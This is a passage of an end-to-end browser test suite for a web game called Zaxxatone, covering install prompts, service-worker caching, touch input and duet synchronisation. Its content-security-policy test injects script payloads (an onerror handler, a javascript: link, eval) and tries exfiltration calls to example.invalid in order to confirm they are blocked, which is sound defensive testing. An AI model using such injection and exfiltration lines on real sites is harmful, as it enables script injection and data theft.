      app: window.__zx.diagnostics().match(/app: .*/)[0],
    }));
    out.push(['the one-file game has no manifest, starts no worker and offers no install', !one.manifest && one.workers === 0 && one.row && quiet.length === 0, JSON.stringify(one)]);
    await plain.close();

    // ---- offering the install
    const offer = await browser.newContext({ viewport: { width: 700, height: 500 }, deviceScaleFactor: 1 });
    const p3 = await offer.newPage();
    await p3.goto(`${base}/index.html`);
    await p3.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    const before = await p3.evaluate(() => ({ row: document.querySelector('#installRow').hidden }));
    const shown = await p3.evaluate(() => {
      const ev = new Event('beforeinstallprompt', { cancelable: true });
      window.__asked = 0;
      ev.prompt = () => {
        window.__asked++;
        return Promise.resolve();
      };
      ev.userChoice = Promise.resolve({ outcome: 'accepted' });
      window.dispatchEvent(ev);
      return { prevented: ev.defaultPrevented, row: !document.querySelector('#installRow').hidden, button: !document.querySelector('#btnInstall').hidden };
    });
    await p3.click('#btnInstall');
    await sleep(200);
    const after = await p3.evaluate(() => ({ asked: window.__asked, button: !document.querySelector('#btnInstall').hidden }));
    out.push(['a browser that offers the install gets a button, and a press asks it once', before.row && shown.prevented && shown.row && shown.button && after.asked === 1 && !after.button, JSON.stringify({ before, shown, after })]);
    await offer.close();

    const iosAgent = 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1';
    const ios = await browser.newContext({ viewport: { width: 390, height: 780 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true, userAgent: iosAgent });
    const p4 = await ios.newPage();
    await p4.goto(`${base}/index.html`);
    await p4.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    const tip = await p4.evaluate(() => ({ row: !document.querySelector('#installRow').hidden, button: !document.querySelector('#btnInstall').hidden, text: document.querySelector('#installHelp').textContent }));
    out.push(['Safari on an iPhone, which has no prompt, is told where to find Add to Home Screen', tip.row && !tip.button && /Share/.test(tip.text) && /Add to Home Screen/.test(tip.text), JSON.stringify(tip)]);
    await ios.close();
    const home = await browser.newContext({ viewport: { width: 390, height: 780 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true, userAgent: iosAgent });
    await home.addInitScript(() => Object.defineProperty(navigator, 'standalone', { value: true }));
    const p5 = await home.newPage();
    await p5.goto(`${base}/index.html`);
    await p5.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
    const inApp = await p5.evaluate(() => ({ row: document.querySelector('#installRow').hidden, app: window.__zx.diagnostics().match(/app: .*/)[0] }));
    out.push(['opened from the Home Screen it offers nothing to install and says it is an app', inApp.row && /opened as an app/.test(inApp.app), JSON.stringify(inApp)]);
    await home.close();

    // ---- a new release: the page that is open gets the new copy, and the old one goes
    const copy = path.join(work, 'site-copy');
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(path.join(root, 'dist/site'), copy, { recursive: true });
    const second = await serveDir(copy);
    try {
      const url2 = `http://127.0.0.1:${second.address().port}/index.html`;
      const rel = await browser.newContext({ viewport: { width: 700, height: 500 }, deviceScaleFactor: 1 });
      const p6 = await rel.newPage();
      await p6.goto(url2);
      await p6.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
      await p6.evaluate(() => navigator.serviceWorker.ready.then(() => true));
      await p6.reload();
      await p6.waitForFunction(() => window.__zx && window.__zx.songs.length > 0 && navigator.serviceWorker.controller, null, { timeout: 15000 });
      // the host answers with an error (an outage, a half-done release): the kept copy is given
      const atlasFile = path.join(copy, 'atlas.png');
      const atlasBytes = fs.readFileSync(atlasFile);
      fs.rmSync(atlasFile);
      await p6.reload();
      await p6.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
      await sleep(600);
      const hostDown = await p6.evaluate(() => (document.querySelector('#toast').hidden ? '' : document.querySelector('#toast').innerText));
      fs.writeFileSync(atlasFile, atlasBytes);
      out.push(['when the host answers a kept file with an error, the kept copy is given', hostDown === '', hostDown]);
      const first = await p6.evaluate(async () => (await caches.keys()).sort());
      // another site's cache is none of the game's business; keep one to see that it is left alone
      await p6.evaluate(async () => {
        await caches.open('somebody-elses');
      });
      const swFile = path.join(copy, 'sw.js');
      fs.writeFileSync(swFile, fs.readFileSync(swFile, 'utf8').replace(/zaxxatone-[0-9a-f]{12}/, 'zaxxatone-aaaaaaaaaaaa'));
      await p6.evaluate(async () => {
        const reg = await navigator.serviceWorker.getRegistration();
        await reg.update();
      });
      let names = [];
      for (let i = 0; i < 40 && !(names.length === 2 && names.includes('zaxxatone-aaaaaaaaaaaa')); i++) {
        await sleep(150);
        names = (await p6.evaluate(async () => caches.keys())).sort();
      }
      out.push(['a new release takes the place of the old copy, and leaves other sites\' caches alone', first.length === 1 && names.join(' ') === 'somebody-elses zaxxatone-aaaaaaaaaaaa', `${first.join(' ')} -> ${names.join(' ')}`]);
      await rel.close();
    } finally {
      second.close();
    }
  } finally {
    await browser.close();
    site.close();
  }
  return out;
}

// The page carries its own content security policy: only the script and the styles it was
// built with may run, and it may fetch nothing. Try to break each rule from inside.
async function flowLockedDown() {
  const out = [];
  const site = await serveDir(path.join(root, 'dist/site'));
  const base = `http://127.0.0.1:${site.address().port}`;
  const pages = [
    ['one file, opened from disk', pageUrl],
    ['two files, from a web server', `${base}/index.html`],
    ['one file, from a web server', `${base}/zaxxatone.html`],
  ];
  try {
    for (const [tag, url] of pages) {
      const browser = await launch({ args: BASE_ARGS });
      try {
        const context = await browser.newContext({ viewport: { width: 640, height: 400 }, deviceScaleFactor: 1 });
        const page = await context.newPage();
        const problems = [];
        const asked = [];
        page.on('console', (m) => {
          if (m.type() === 'error' || m.type() === 'warning') problems.push(`${m.type()}: ${m.text()}`);
        });
        page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
        page.on('requestfinished', (r) => asked.push(r.url()));
        await page.goto(url);
        await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
        await sleep(400);
        const start = await page.evaluate(() => ({
          title: document.title,
          policy: (document.querySelector('meta[http-equiv="Content-Security-Policy"]') || {}).content || '',
          toast: document.querySelector('#toast').hidden ? '' : document.querySelector('#toast').innerText,
          cards: document.querySelectorAll('button.song').length,
        }));
        out.push([`${tag}: starts as Zaxxatone with its songs and scenery, no complaints`, start.title === 'Zaxxatone' && start.cards === songs.length && start.toast === '' && problems.length === 0, `${start.title}, ${start.cards} cards ${start.toast} ${problems.join(' | ')}`]);
        out.push([`${tag}: the policy allows nothing by default and names its scripts by hash`, /default-src 'none'/.test(start.policy) && /script-src 'sha256-/.test(start.policy) && !/unsafe/.test(start.policy), start.policy.slice(0, 90)]);
        const outside = asked.filter((u) => !u.startsWith('file:') && !u.startsWith(base) && !u.startsWith('data:'));
        out.push([`${tag}: nothing is fetched from anywhere else`, outside.length === 0, outside.join(' ')]);

        // now try to break out
        const tried = await page.evaluate(async () => {
          const seen = [];
          document.addEventListener('securitypolicyviolation', (e) => seen.push(e.effectiveDirective));
          const done = {};
          // Code the test tool runs directly is let past the policy's ban on eval (as a browser's
          // own console is). After a timer it is the page's own turn, and the policy applies.
          await new Promise((r) => setTimeout(r, 30));
          const sc = document.createElement('script');
          sc.textContent = 'window.__ran = "inline"';
          document.body.appendChild(sc);
          const ext = document.createElement('script');
          ext.src = 'https://example.invalid/x.js';
          document.body.appendChild(ext);
          const div = document.createElement('div');
          div.innerHTML = '<img src="x:" onerror="window.__ran = \'handler\'"><a id="jsurl" href="javascript:window.__ran=\'url\'">x</a>';
          document.body.appendChild(div);
          div.querySelector('#jsurl').click();
          try {
            done.evalRan = eval('1 + 1') === 2;
          } catch {
            done.evalRan = false;
          }
          try {
            done.fnRan = new Function('return 3')() === 3;
          } catch {
            done.fnRan = false;
          }
          const style = document.createElement('style');
          style.textContent = 'h1 { letter-spacing: 77px }';
          document.head.appendChild(style);
          try {
            await fetch('https://example.invalid/steal?x=1');
            done.fetched = true;
          } catch {
            done.fetched = false;
          }
          done.beacon = navigator.sendBeacon ? navigator.sendBeacon('https://example.invalid/b', 'x') : false;
          const img = new Image();
          img.src = 'https://example.invalid/pixel.png';
          await new Promise((r) => setTimeout(r, 300));
          done.ran = window.__ran || '';
          done.styled = getComputedStyle(document.querySelector('h1')).letterSpacing === '77px';
          done.seen = [...new Set(seen)].sort();
          return done;
        });
        out.push([`${tag}: script put into the page does not run (inline, from elsewhere, in a handler, in a link, through eval)`, tried.ran === '' && !tried.evalRan && !tried.fnRan, JSON.stringify({ ran: tried.ran, eval: tried.evalRan, fn: tried.fnRan })]);
        out.push([`${tag}: styles put into the page are not applied`, !tried.styled, String(tried.styled)]);
        out.push([`${tag}: the page cannot send anything anywhere`, !tried.fetched && ['connect-src', 'img-src'].every((d) => tried.seen.includes(d)), JSON.stringify({ fetched: tried.fetched, beacon: tried.beacon, seen: tried.seen })]);
      } finally {
        await browser.close();
      }
    }
  } finally {
    site.close();
  }

  // The handle these tests steer the game by exists only in a browser under automation.
  const browser = await launch({ args: [...BASE_ARGS, '--disable-blink-features=AutomationControlled'] });
  try {
    const page = await (await browser.newContext({ viewport: { width: 640, height: 400 } })).newPage();
    await page.goto(pageUrl);
    await page.waitForFunction(() => document.querySelectorAll('button.song').length > 0, null, { timeout: 15000 });
    const plain = await page.evaluate(() => ({ webdriver: navigator.webdriver, handle: typeof window.__zx, old: typeof window.__pp, cards: document.querySelectorAll('button.song').length }));
    out.push(['an ordinary browser: the game runs and the test handle is not there', plain.webdriver === false && plain.handle === 'undefined' && plain.old === 'undefined' && plain.cards === songs.length, JSON.stringify(plain)]);
  } finally {
    await browser.close();
  }
  return out;
}

// Real fingers. Everything above steers with the mouse; a phone sends touch events, and those
// are what the game goes by wherever a browser has them (src/main.js, src/fingers.js).
async function flowFingers() {
  const out = [];
  const song = songById(JBC);
  const pitches = [...new Set(song.notes.map((n) => n.midi))].sort((a, b) => a - b);
  const s = await open({ viewport: { width: 390, height: 780 }, touch: true });
  try {
    const { page } = s;
    const cdp = await page.context().newCDPSession(page);
    // what Chromium's own touch screen sends: touch events and pointer events both, as a phone does
    const touch = (type, points) => cdp.send('Input.dispatchTouchEvent', { type, touchPoints: points.map(([id, x, y]) => ({ id, x: Math.round(x), y: Math.round(y) })) });
    const look = () =>
      page.evaluate(() => {
        const z = window.__zx;
        const r = z.renderer;
        const s = r.strip;
        return {
          rect: r.stripRect(),
          yOf: Object.fromEntries(s.marks.map((k) => [k.midi, (s.y + (s.hi + 0.5 - k.midi) * s.semi) / r.dpr])),
          touch: { ...z.game.touch },
          ship: z.game.shipMidi,
          state: z.game.state,
          down: z.fingers.list.map((f) => f.id),
          playing: z.fingers.playing,
          sounding: !!(z.audio._touch && z.audio._touch.on),
          touchEvents: 'ontouchstart' in window,
        };
      });
    await page.click('#modes button[data-mode="touch"]');
    await page.click(`button.song[data-id="${song.id}"]`);
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    let v = await look();
    const x = v.rect.x + v.rect.w / 2;
    const [low, mid, high] = [pitches[0], pitches[1], pitches[pitches.length - 1]];
    const at = (midi, want) => Math.abs(midi - want) < 0.12;
    out.push(['fingers: this browser has touch events, as a phone has', v.touchEvents === true, '']);

    // one finger: press, slide, lift
    await touch('touchStart', [[0, x, v.yOf[mid]]]);
    await sleep(120);
    let w = await look();
    out.push(['fingers: a press on the strip plays the note there, once (not once for each kind of event)', w.touch.on && at(w.touch.midi, mid) && w.down.length === 1 && /^t/.test(w.down[0]) && w.sounding, JSON.stringify({ touch: w.touch, down: w.down, sounding: w.sounding })]);
    await page.waitForFunction((want) => Math.abs(window.__zx.game.shipMidi - want) < 0.15, mid, { timeout: 3000 }).catch(() => {});
    w = await look();
    out.push(['fingers: the ship flies to the finger', Math.abs(w.ship - mid) < 0.15, `${w.ship.toFixed(3)} for ${mid}`]);
    await touch('touchMove', [[0, x + 3, v.yOf[high]]]);
    await sleep(120);
    w = await look();
    out.push(['fingers: sliding moves the note', w.touch.on && at(w.touch.midi, high), `${w.touch.midi.toFixed(3)} for ${high}`]);
    await page.waitForFunction((want) => Math.abs(window.__zx.game.shipMidi - want) < 0.15, high, { timeout: 3000 }).catch(() => {});
    w = await look();
    out.push(['fingers: and the ship follows the slide', Math.abs(w.ship - high) < 0.15, `${w.ship.toFixed(3)} for ${high}`]);

    // a second finger takes the note, and slides it; when both lift the note ends
    await touch('touchStart', [
      [0, x + 3, v.yOf[high]],
      [1, x + 150, v.yOf[low]],
    ]);
    await sleep(120);
    w = await look();
    out.push(['fingers: a second finger takes the note', w.touch.on && at(w.touch.midi, low) && w.down.length === 2, JSON.stringify({ touch: w.touch, down: w.down })]);
    await touch('touchMove', [
      [0, x + 3, v.yOf[high]],
      [1, x + 150, v.yOf[mid]],
    ]);
    await sleep(120);
    w = await look();
    out.push(['fingers: and slides it, while the first finger stays where it is', w.touch.on && at(w.touch.midi, mid) && w.down.length === 2, JSON.stringify({ touch: w.touch, down: w.down })]);
    await touch('touchEnd', []);
    await sleep(120);
    w = await look();
    out.push(['fingers: when the fingers lift the note ends', w.touch.on === false && w.down.length === 0 && !w.sounding, JSON.stringify({ touch: w.touch, down: w.down, sounding: w.sounding })]);
    // (Chromium's touch screen can only lift all of its fingers at once, so the lift of one
    // of two is a made-up touch event: the first finger has the note back.)
    await fakeTouch(page, 'touchstart', [81, x, v.yOf[high]], [[81, x, v.yOf[high]]]);
    await fakeTouch(page, 'touchstart', [82, x + 150, v.yOf[low]], [
      [81, x, v.yOf[high]],
      [82, x + 150, v.yOf[low]],
    ]);
    w = await look();
    const stolen = w.touch.on && at(w.touch.midi, low);
    await fakeTouch(page, 'touchend', [82, x + 150, v.yOf[low]], [[81, x, v.yOf[high]]]);
    w = await look();
    out.push(['fingers: when the second finger lifts, the first has the note back', stolen && w.touch.on && at(w.touch.midi, high) && w.down.join() === 't81', JSON.stringify({ stolen, touch: w.touch, down: w.down })]);
    await fakeTouch(page, 'touchend', [81, x, v.yOf[high]], []);
    w = await look();
    out.push(['fingers: and when that one lifts too the note ends', w.touch.on === false && w.down.length === 0 && !w.sounding, JSON.stringify({ touch: w.touch, down: w.down, sounding: w.sounding })]);

    // a press at the very edge of the screen, where a phone's browser has gestures of its own
    await touch('touchStart', [[0, 1, v.yOf[mid]]]);
    await sleep(120);
    w = await look();
    out.push(['fingers: a press at the very edge of the screen plays', w.touch.on && at(w.touch.midi, mid), JSON.stringify(w.touch)]);
    await touch('touchEnd', []);
    await sleep(80);

    // A lift the browser never reports. The next press must play all the same, and the note
    // of the lost one must not be left sounding once nothing is on the screen.
    const claimed = await fakeTouch(page, 'touchstart', [91, x, v.yOf[mid]], [[91, x, v.yOf[mid]]]);
    out.push(['fingers: the page takes the press for itself (no scrolling, zooming or swiping away under it)', claimed === true, `${claimed}`]);
    w = await look();
    const first = w.touch.on && at(w.touch.midi, mid);
    // ...finger 91 goes without a touchend; a new finger comes down, alone on the screen
    await fakeTouch(page, 'touchstart', [92, x, v.yOf[high]], [[92, x, v.yOf[high]]]);
    w = await look();
    out.push(['fingers: after a lift that was never reported, the next press plays', first && w.touch.on && at(w.touch.midi, high) && w.down.join() === 't92', JSON.stringify({ first, touch: w.touch, down: w.down })]);
    await fakeTouch(page, 'touchmove', [92, x, v.yOf[low]], [[92, x, v.yOf[low]]]);
    w = await look();
    out.push(['fingers: and slides', w.touch.on && at(w.touch.midi, low), JSON.stringify(w.touch)]);
    await fakeTouch(page, 'touchend', [92, x, v.yOf[low]], []);
    w = await look();
    out.push(['fingers: and ends, with no note left sounding', w.touch.on === false && w.down.length === 0 && !w.sounding, JSON.stringify({ touch: w.touch, down: w.down, sounding: w.sounding })]);
    // the same with the lift lost while another finger stays down: the list of fingers tells
    await fakeTouch(page, 'touchstart', [93, x, v.yOf[mid]], [[93, x, v.yOf[mid]]]);
    await fakeTouch(page, 'touchstart', [94, x + 150, v.yOf[high]], [
      [93, x, v.yOf[mid]],
      [94, x + 150, v.yOf[high]],
    ]);
    await fakeTouch(page, 'touchmove', [93, x, v.yOf[low]], [[93, x, v.yOf[low]]]); // 94 has gone without a word
    w = await look();
    out.push(['fingers: a finger that left without a word no longer holds the note', w.touch.on && at(w.touch.midi, low) && w.down.join() === 't93', JSON.stringify({ touch: w.touch, down: w.down })]);
    await fakeTouch(page, 'touchcancel', [93, x, v.yOf[low]], []);
    w = await look();
    out.push(['fingers: a press the browser takes away (touchcancel) ends the note', w.touch.on === false && w.down.length === 0, JSON.stringify({ touch: w.touch, down: w.down })]);

    // a finger that stays down through a pause plays on afterwards; one that lifts meanwhile does not
    await touch('touchStart', [[0, x, v.yOf[mid]]]);
    await sleep(80);
    await page.evaluate(() => window.__zx.game.pause('user'));
    w = await look();
    const quiet = w.state === 'paused' && !w.sounding;
    await page.evaluate(() => window.__zx.game.resume());
    await sleep(80);
    w = await look();
    out.push(['fingers: a finger held through a pause plays on when the flight goes on', quiet && w.state === 'playing' && w.touch.on && w.sounding && at(w.touch.midi, mid), JSON.stringify({ quiet, state: w.state, touch: w.touch, sounding: w.sounding })]);
    await page.evaluate(() => window.__zx.game.pause('user'));
    await touch('touchEnd', []);
    await page.evaluate(() => window.__zx.game.resume());
    await sleep(80);
    w = await look();
    out.push(['fingers: a finger lifted during a pause is not playing when the flight goes on', w.state === 'playing' && w.touch.on === false && !w.sounding, JSON.stringify({ state: w.state, touch: w.touch, sounding: w.sounding })]);

    // out of sight, every press is over: no lift is reported to a hidden page
    await touch('touchStart', [[0, x, v.yOf[mid]]]);
    await sleep(80);
    await page.evaluate(() => {
      Object.defineProperty(document, 'hidden', { configurable: true, get: () => true });
      document.dispatchEvent(new Event('visibilitychange'));
    });
    w = await look();
    out.push(['fingers: a page that goes out of sight lets go of every press', w.touch.on === false && w.down.length === 0 && w.state === 'paused', JSON.stringify({ touch: w.touch, down: w.down, state: w.state })]);
    await page.evaluate(() => {
      delete document.hidden;
      document.dispatchEvent(new Event('visibilitychange'));
    });
    await touch('touchEnd', []);

    // the flight report says how the presses came in
    const report = await page.evaluate(() => window.__zx.flightReportText());
    const has = (re) => re.test(report);
    out.push([
      'fingers: the flight report says how the presses came in, and where the ship was for each note',
      has(/touch input: fingers by touch events/) && has(/pitch strip: at the left edge, across \d+ to \d+/) && has(/events: .*touchstart \d+/) && has(/lift not reported/) && has(/song: a finger was down \d+% of the time/) && has(/# note beats finger +ship +down +first/),
      report.split('\n').filter((l) => /touch input|pitch strip|events:|finger was down/.test(l)).join(' / '),
    ]);
    if (wantShots) fs.writeFileSync(path.join(work, 'fingers-report.txt'), report);
    out.push(['fingers: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// Two copies of the game, each in a frame of one page, wired to each other the way two devices
// in a room are: each one's "microphone" is its own sound, late by what its speaker and
// microphone take, plus the other one's, faint, plus a little noise. One starts a duet and the
// other joins it; the two flights have to begin at the same moment in the room.
async function flowDuet() {
  const out = [];
  const dir = path.join(work, 'duet');
  fs.rmSync(dir, { recursive: true, force: true });
  fs.cpSync(path.join(root, 'dist/site'), dir, { recursive: true });
  fs.writeFileSync(
    path.join(dir, 'two.html'),
    '<!DOCTYPE html><title>two devices</title><style>html,body{height:100%;margin:0;background:#000;display:flex}iframe{border:0;width:50%;height:100%}</style><iframe id="a" src="index.html?duet"></iframe><iframe id="b" src="index.html?duet"></iframe>',
  );
  const site = await serveDir(dir);
  const browser = await launch({ args: BASE_ARGS });
  try {
    const context = await browser.newContext({ viewport: { width: 900, height: 700 }, deviceScaleFactor: 1 });
    const page = await context.newPage();
    const problems = [];
    page.on('console', (m) => {
      if (m.type() === 'error' || m.type() === 'warning') problems.push(`${m.type()}: ${m.text()}`);
    });
    page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
    await page.goto(`http://127.0.0.1:${site.address().port}/two.html`);
    // on trial: the plain address does not offer it
    await page.goto(`http://127.0.0.1:${site.address().port}/index.html`);
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
    await page.click('#modes button[data-mode="touch"]');
    out.push(['duet: not offered on the plain address, only with ?duet', await page.evaluate(() => document.querySelector('#duetRow').hidden), '']);
    await page.goto(`http://127.0.0.1:${site.address().port}/two.html`);
    const A = await (await page.waitForSelector('#a')).contentFrame();
    const B = await (await page.waitForSelector('#b')).contentFrame();
    for (const f of [A, B]) {
      await f.waitForFunction(() => window.__zx && window.__zx.songs.length > 0, null, { timeout: 15000 });
      await f.click('#modes button[data-mode="listen"]');
    }
    out.push(['duet: not offered in Demo', await A.evaluate(() => document.querySelector('#duetRow').hidden), '']);
    for (const f of [A, B]) {
      await f.click('#modes button[data-mode="touch"]');
      await f.evaluate(() => window.__zx.audio.unlock());
    }
    out.push(['duet: offered in Touch, and off until asked for', await A.evaluate(() => !document.querySelector('#duetRow').hidden && document.querySelector('#duetRoles button[data-duet=""]').getAttribute('aria-pressed') === 'true' && document.querySelector('#duetHelp').hidden), '']);

    // the room. How late each device's speaker is, and its microphone (s)
    const OUT = { a: 0.03, b: 0.04 };
    const IN = { a: 0.015, b: 0.03 };
    const LOOP = { a: OUT.a + IN.a, b: OUT.b + IN.b };
    await page.evaluate(({ OUT, IN }) => {
      const zx = { a: document.querySelector('#a').contentWindow.__zx, b: document.querySelector('#b').contentWindow.__zx };
      const outOf = {};
      const speaker = {};
      for (const k of ['a', 'b']) {
        const ctx = zx[k].audio.ctx;
        speaker[k] = ctx.createDelay(1);
        speaker[k].delayTime.value = OUT[k];
        zx[k].audio.master.connect(speaker[k]);
        outOf[k] = ctx.createMediaStreamDestination();
        speaker[k].connect(outOf[k]);
      }
      window.__room = {};
      for (const [k, other] of [['a', 'b'], ['b', 'a']]) {
        const ctx = zx[k].audio.ctx;
        const mix = ctx.createGain();
        const late = (node) => {
          const d = ctx.createDelay(1);
          d.delayTime.value = IN[k];
          node.connect(d);
          return d;
        };
        const ownGain = ctx.createGain();
        ownGain.gain.value = 0.6;
        speaker[k].connect(ownGain).connect(mix);
        const from = ctx.createMediaStreamSource(outOf[other].stream);
        const theirs = ctx.createGain();
        theirs.gain.value = 0.1;
        from.connect(theirs).connect(mix);
        const hiss = ctx.createBufferSource();
        const nb = ctx.createBuffer(1, ctx.sampleRate * 2, ctx.sampleRate);
        const d = nb.getChannelData(0);
        for (let i = 0; i < d.length; i++) d[i] = (Math.random() * 2 - 1) * 0.002;
        hiss.buffer = nb;
        hiss.loop = true;
        hiss.connect(mix);
        hiss.start();
        zx[k].mic.attachNode(late(mix));
        // for the measurement: this device's own sound and the other's, as its microphone gets them
        const tap = (node) => {
          const an = ctx.createAnalyser();
          an.fftSize = 32768;
          late(node).connect(an);
          return an;
        };
        window.__room[k] = { ctx, own: tap(ownGain), theirs: tap(theirs), zx: zx[k], quiet: () => (ownGain.gain.value = 0), loud: () => (ownGain.gain.value = 0.6) };
      }
    }, { OUT, IN });

    // the one who joins is ready first, and waits
    await B.click('#duetRoles button[data-duet="follow"]');
    out.push(['duet: choosing a part explains what to do', await B.evaluate(() => /same song/.test(document.querySelector('#duetHelp').innerText)), '']);
    await B.click('button.song[data-id="warm-up"]');
    await B.waitForFunction(() => !document.querySelector('#duet').hidden);
    await B.waitForFunction(() => document.querySelector('#duetText').innerText !== '', null, { timeout: 3000 }).catch(() => {});
    const checking = await B.evaluate(() => ({ state: window.__zx.duetState().state, text: document.querySelector('#duetText').innerText }));
    out.push(['duet: a device first checks that it can hear itself', checking.state === 'checking' && /hear itself/.test(checking.text), JSON.stringify(checking)]);
    await B.waitForFunction(() => window.__zx.duetState().state === 'listening', null, { timeout: 5000 });
    await sleep(1200);
    const waiting = await B.evaluate(() => ({ state: window.__zx.duetState() && window.__zx.duetState().state, text: document.querySelector('#duetText').innerText, game: window.__zx.game.state }));
    out.push(['duet: the one who joins listens, and starts nothing by itself', waiting.state === 'listening' && /Listening/.test(waiting.text) && waiting.game === 'idle', JSON.stringify(waiting)]);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'duet-waiting.png') });

    await A.click('#duetRoles button[data-duet="lead"]');
    await A.click('button.song[data-id="warm-up"]');
    await A.waitForFunction(() => /Ticking|answering/.test(document.querySelector('#duetText').innerText), null, { timeout: 5000 });
    // the two line up and count down together
    for (const f of [A, B]) await f.waitForFunction(() => window.__zx.duetState() && window.__zx.duetState().state === 'counting', null, { timeout: 30000 });
    await sleep(100);
    const counting = await page.evaluate(() => {
      const of = (id) => {
        const w = document.querySelector(id).contentWindow;
        const d = w.__zx.duetState();
        return { state: d && d.state, count: w.document.querySelector('#duetCount').innerText, loop: d && d.loop, known: d && d.loopKnown };
      };
      return { a: of('#a'), b: of('#b') };
    });
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'duet-counting.png') });
    out.push(['duet: both show the countdown, with the same number', counting.a.state === 'counting' && counting.b.state === 'counting' && /^[1-8]$/.test(counting.a.count) && Math.abs(Number(counting.a.count) - Number(counting.b.count)) <= 1, JSON.stringify(counting)]);
    out.push([
      'duet: each device has measured how late its own sound is',
      counting.a.known && counting.b.known && Math.abs(counting.a.loop - LOOP.a) < 0.012 && Math.abs(counting.b.loop - LOOP.b) < 0.012,
      `${Math.round(counting.a.loop * 1000)} ms for ${LOOP.a * 1000}, ${Math.round(counting.b.loop * 1000)} ms for ${LOOP.b * 1000}`,
    ]);
    for (const f of [A, B]) await f.waitForFunction(() => window.__zx.game.state === 'countin', null, { timeout: 15000 });
    // The first click of each count-in, as the joiner's microphone gets them: together.
    const m = await page.evaluate(async () => {
      const first = (an, ctx, from) => {
        const buf = new Float32Array(an.fftSize);
        an.getFloatTimeDomainData(buf);
        const end = ctx.currentTime;
        const t = (i) => end - (buf.length - 1 - i) / ctx.sampleRate;
        let peak = 0;
        for (let i = 0; i < buf.length; i++) if (t(i) > from) peak = Math.max(peak, Math.abs(buf[i]));
        for (let i = 0; i < buf.length; i++) if (t(i) > from && Math.abs(buf[i]) > peak * 0.2) return t(i);
        return NaN;
      };
      const res = {};
      for (const k of ['a', 'b']) {
        const r = window.__room[k];
        const t0 = r.zx.game.run.t0;
        while (r.ctx.currentTime < t0 + 0.3) await new Promise((ok) => setTimeout(ok, 20));
        // after the last tick of the countdown has died away, before the count-in
        res[k] = { t0, own: first(r.own, r.ctx, t0 - 0.3) - t0, theirs: first(r.theirs, r.ctx, t0 - 0.3) - t0, title: r.zx.game.song.title, mode: r.zx.game.mode };
      }
      return res;
    });
    const gap = m.b.theirs - m.b.own;
    out.push(['duet: at the joiner’s microphone the two count-ins begin within 10 ms of each other', Math.abs(gap) < 0.01, `${(gap * 1000).toFixed(1)} ms (own ${(m.b.own * 1000).toFixed(1)} ms after asking, the other's ${(m.b.theirs * 1000).toFixed(1)})`]);
    const back = m.a.theirs - m.a.own;
    out.push(['duet: at the starter’s microphone the joiner is late by no more than the sound’s way there and back', back > -0.01 && back < 0.2, `${(back * 1000).toFixed(1)} ms`]);
    const hud = await page.evaluate(() => ['#a', '#b'].map((id) => document.querySelector(id).contentWindow.document.querySelector('#hudTitle').innerText));
    out.push(['duet: both fly the song, in Touch, and say it is a duet', m.a.mode === 'touch' && m.b.mode === 'touch' && hud.every((h) => /^Duet · /.test(h)), hud.join(' | ')]);
    const report = await B.evaluate(() => window.__zx.flightReportText());
    out.push(['duet: the flight report says how the two were lined up', /duet: joined here; this device's sound, out and in again: \d+ ms, measured, at level [\d.]+; ticks of the other device heard: \d+/.test(report), (report.split('\n').find((l) => /duet:/.test(l)) || '').trim()]);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'duet-flying.png') });

    // back on the menu: a device alone ticks, says what to do, and stops at Cancel
    await A.evaluate(() => window.__zx.showMenu());
    await B.evaluate(() => window.__zx.showMenu());
    await A.click('button.song[data-id="warm-up"]');
    await A.waitForFunction(() => /Ticking/.test(document.querySelector('#duetText').innerText), null, { timeout: 5000 });
    await sleep(2500);
    const alone = await A.evaluate(() => ({ state: window.__zx.duetState().state, heard: window.__zx.duetState().heard, game: window.__zx.game.state }));
    out.push(['duet: a starter that gets no answer goes on ticking and starts nothing', alone.state === 'ticking' && alone.heard === 0 && alone.game === 'idle', JSON.stringify(alone)]);
    await A.click('#duetCancel');
    // a device with its volume down: it does not begin, and asks for more
    await page.evaluate(() => window.__room.a.quiet());
    await A.click('button.song[data-id="warm-up"]');
    await A.waitForFunction(() => /Turn the volume up/.test(document.querySelector('#duetText').innerText), null, { timeout: 6000 });
    await sleep(1500);
    const low = await A.evaluate(() => ({ state: window.__zx.duetState().state, unheard: window.__zx.duetState().unheard }));
    out.push(['duet: a device that cannot hear itself asks for the volume to be turned up, and does not begin', low.state === 'checking' && low.unheard, JSON.stringify(low)]);
    await page.evaluate(() => window.__room.a.loud());
    await A.waitForFunction(() => window.__zx.duetState().state === 'ticking', null, { timeout: 6000 });
    out.push(['duet: with the volume up it finds itself and goes on', /Ticking/.test(await A.evaluate(() => document.querySelector('#duetText').innerText)), '']);
    await A.click('#duetCancel');
    const after = await A.evaluate(() => ({ sheet: document.querySelector('#duet').hidden, duet: window.__zx.duetState(), menu: !document.querySelector('#menu').hidden }));
    out.push(['duet: Cancel puts the sheet away and stops the ticking', after.sheet && after.duet === null && after.menu, JSON.stringify(after)]);
    await A.click('#duetRoles button[data-duet=""]');
    await A.click('button.song[data-id="warm-up"]');
    await A.waitForFunction(() => window.__zx.game.state === 'countin', null, { timeout: 10000 });
    out.push(['duet: with Duet off a song starts as it always did', await A.evaluate(() => document.querySelector('#hudTitle').innerText === window.__zx.game.song.title), '']);
    out.push(['duet: no console errors', problems.length === 0, problems.join(' | ')]);
  } finally {
